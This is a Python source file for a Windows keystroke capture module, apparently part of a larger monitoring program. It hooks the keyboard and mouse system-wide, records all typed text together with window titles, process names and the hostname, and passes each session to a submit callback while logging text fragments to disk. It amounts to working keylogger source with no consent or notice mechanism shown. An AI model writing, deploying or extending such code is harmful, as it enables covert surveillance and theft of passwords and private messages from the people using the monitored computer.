"""
Keystroke Capture Module
========================
Captures keystrokes with correct keyboard layout detection.
Uses Queue-based async processing to prevent Windows hook freezing.
"""

import threading
import time
import ctypes
import ctypes.wintypes
import queue
from datetime import datetime
from pynput import keyboard, mouse
import psutil
import socket
import traceback
import os

# Windows API setup
user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

# Set correct return types for 64-bit compatibility
user32.GetKeyboardLayout.restype = ctypes.c_void_p
user32.GetAsyncKeyState.restype = ctypes.c_short
user32.GetKeyState.restype = ctypes.c_short
user32.MapVirtualKeyExW.restype = ctypes.c_uint
user32.ToUnicodeEx.restype = ctypes.c_int


class KeyEntry:
    """Represents one text input session"""

    def __init__(self, window_title, process_name, process_path, pc_name):
        self.window_title = window_title
        self.process_name = process_name
        self.process_path = process_path
        self.pc_name = pc_name
        self.start_time = datetime.now()
        self.end_time = datetime.now()
        self.text = ""
        self.key_count = 0
        self.trigger = None

    def add_char(self, char):
        self.text += char
        self.key_count += 1
        self.end_time = datetime.now()

    def to_dict(self):
        return {
            "pc_name": self.pc_name,
            "window_title": self.window_title,
            "process_name": self.process_name,
            "process_path": self.process_path,
            "start_time": self.start_time.isoformat(),
            "end_time": self.end_time.isoformat(),
            "start_time_display": self.start_time.strftime("%d/%m/%Y %H:%M:%S"),
            "end_time_display": self.end_time.strftime("%d/%m/%Y %H:%M:%S"),
            "text": self.text,
            "key_count": self.key_count,
            "trigger": self.trigger,
        }


def _log_debug(msg):
    """Write debug log to file"""
    try:
        path = r"C:\HPT\key_debug.log" if os.path.exists(r"C:\HPT") else "key_debug.log"
        with open(path, "a", encoding="utf-8") as f:
            t = datetime.now().strftime("%H:%M:%S")
            f.write(f"[{t}] {msg}\n")
    except:
        pass


class KeystrokeCapture:
    """Captures keystrokes with non-blocking hook callbacks"""

    def __init__(self, on_submit_callback=None):
        self.pc_name = socket.gethostname()
        self.current_entry = None
        self.on_submit_callback = on_submit_callback
        self.running = False

        # Queue for async processing (keeps hooks fast, prevents freezing)
        self.submit_queue = queue.Queue()

        # Window info cache
        self.last_hwnd = None
        self.cached_process_info = None

    def _translate_vk(self, vk_code):
        """
        Translate virtual key code to the correct character
        using the FOREGROUND WINDOW's keyboard layout.
        """
        try:
            hwnd = user32.GetForegroundWindow()
            tid = user32.GetWindowThreadProcessId(hwnd, None)
            hkl = user32.GetKeyboardLayout(tid)
            scan = user32.MapVirtualKeyExW(vk_code, 0, hkl)

            state = (ctypes.c_ubyte * 256)()
            if user32.GetAsyncKeyState(0x10) & 0x8000:  # Shift
                state[0x10] = 0x80
            if user32.GetAsyncKeyState(0x11) & 0x8000:  # Ctrl
                state[0x11] = 0x80
            if user32.GetAsyncKeyState(0x12) & 0x8000:  # Alt
                state[0x12] = 0x80
            if user32.GetKeyState(0x14) & 0x0001:  # CapsLock
                state[0x14] = 0x01

            buf = (ctypes.c_wchar * 5)()
            n = user32.ToUnicodeEx(vk_code, scan, state, buf, 5, 0, hkl)

            if n > 0:
                return buf.value[:n]
            elif n < 0:
                user32.ToUnicodeEx(vk_code, scan, state, buf, 5, 0, hkl)
        except Exception:
            pass
        return None

    def _get_window_info_optimized(self):
        """Get window info with caching (fast)"""
        try:
            hwnd = user32.GetForegroundWindow()

            length = user32.GetWindowTextLengthW(hwnd)
            buf = ctypes.create_unicode_buffer(length + 1)
            user32.GetWindowTextW(hwnd, buf, length + 1)
            window_title = buf.value or "Desktop"

            if hwnd == self.last_hwnd and self.cached_process_info:
                info = self.cached_process_info.copy()
                info["window_title"] = window_title
                return info

            pid = ctypes.wintypes.DWORD()
            user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))

            process_name = "Unknown"
            process_path = "N/A"
            try:
                p = psutil.Process(pid.value)
                process_name = p.name()
                try:
                    process_path = p.exe()
                except (psutil.AccessDenied, psutil.NoSuchProcess):
                    pass
            except:
                pass

            self.last_hwnd = hwnd
            self.cached_process_info = {
                "process_name": process_name,
                "process_path": process_path,
            }

            result = self.cached_process_info.copy()
            result["window_title"] = window_title
            _log_debug(f"Window: {process_name} - {window_title[:50]}")
            return result

        except Exception:
            return {"window_title": "Error", "process_name": "Error", "process_path": "N/A"}

    def _get_or_create_entry(self):
        """Create or reuse current entry, flush on window change"""
        info = self._get_window_info_optimized()

        if self.current_entry and self.current_entry.window_title != info["window_title"]:
            self._flush_entry(trigger="Window Change")

        if self.current_entry is None:
            self.current_entry = KeyEntry(
                window_title=info["window_title"],
                process_name=info["process_name"],
                process_path=info["process_path"],
                pc_name=self.pc_name,
            )

        return self.current_entry

    def _flush_entry(self, trigger=None):
        """Queue entry for background processing (NON-BLOCKING - returns instantly)"""
        if self.current_entry and self.current_entry.text.strip():
            self.current_entry.trigger = trigger
            # Put into queue - this is thread-safe and instant
            self.submit_queue.put(self.current_entry)
        self.current_entry = None

    def _worker(self):
        """Background worker that processes queued entries (runs in separate thread)"""
        _log_debug("Worker thread started")
        while self.running:
            try:
                entry = self.submit_queue.get(timeout=1)
                if self.on_submit_callback:
                    try:
                        self.on_submit_callback(entry)
                        _log_debug(f"Sent: {entry.trigger} | {entry.text[:50]}")
                    except Exception:
                        _log_debug(f"Callback error: {traceback.format_exc()}")
            except queue.Empty:
                continue

    def on_press(self, key):
        """Keyboard event callback (must return fast!)"""
        try:
            entry = self._get_or_create_entry()

            if key == keyboard.Key.enter:
                entry.add_char("\n")
                if entry.text.strip():
                    self._flush_entry(trigger="Enter Key")

            elif key == keyboard.Key.space:
                entry.add_char(" ")

            elif key == keyboard.Key.backspace:
                if entry.text:
                    entry.text = entry.text[:-1]

            elif key == keyboard.Key.tab:
                entry.add_char("\t")

            else:
                vk = getattr(key, 'vk', None)
                if vk is not None:
                    char = self._translate_vk(vk)
                    if char and char.isprintable():
                        entry.add_char(char)

        except Exception:
            _log_debug(f"on_press error: {traceback.format_exc()}")

    def on_click(self, x, y, button, pressed):
        """Mouse click callback (must return fast! NO LOCKS!)"""
        try:
            if pressed and button == mouse.Button.left:
                # No lock needed - just check and queue
                if self.current_entry and self.current_entry.text.strip():
                    self._flush_entry(trigger="Mouse Click")
        except Exception:
            pass  # Must not crash the hook

    def start(self):
        """Start capturing"""
        self.running = True
        _log_debug("Starting listeners...")

        # Start background worker FIRST
        worker = threading.Thread(target=self._worker, daemon=True)
        worker.start()

        # Start listeners
        self.keyboard_listener = keyboard.Listener(on_press=self.on_press)
        self.keyboard_listener.start()

        self.mouse_listener = mouse.Listener(on_click=self.on_click)
        self.mouse_listener.start()

        _log_debug("All listeners started OK")
        self.keyboard_listener.join()

    def stop(self):
        """Stop capturing"""
        self.running = False
        if getattr(self, "keyboard_listener", None):
            self.keyboard_listener.stop()
        if getattr(self, "mouse_listener", None):
            self.mouse_listener.stop()
